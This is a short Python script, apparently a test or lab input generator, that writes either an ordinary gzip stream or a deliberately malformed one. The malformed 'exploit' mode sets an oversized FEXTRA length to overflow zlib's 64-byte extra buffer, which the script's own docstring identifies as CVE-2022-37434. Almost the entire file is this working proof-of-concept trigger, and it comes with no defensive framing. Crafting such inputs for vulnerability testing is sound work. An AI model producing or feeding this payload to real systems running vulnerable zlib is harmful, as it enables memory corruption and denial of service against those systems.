#!/usr/bin/env python3
"""Write a gzip stream to stdout. 'benign' = normal gzip of a short text;
'exploit' = FLG.FEXTRA with XLEN far larger than the 64-byte extra buffer,
which zlib <= 1.2.11 copies past (CVE-2022-37434) when fed byte by byte."""
import gzip, struct, sys
if sys.argv[1] == "benign":
    sys.stdout.buffer.write(gzip.compress(b"hello from a normal client\n"))
else:
    xlen = 0x4000
    hdr = b"\x1f\x8b\x08\x04" + b"\x00" * 4 + b"\x00\x03" + struct.pack("<H", xlen)
    sys.stdout.buffer.write(hdr + b"A" * xlen)
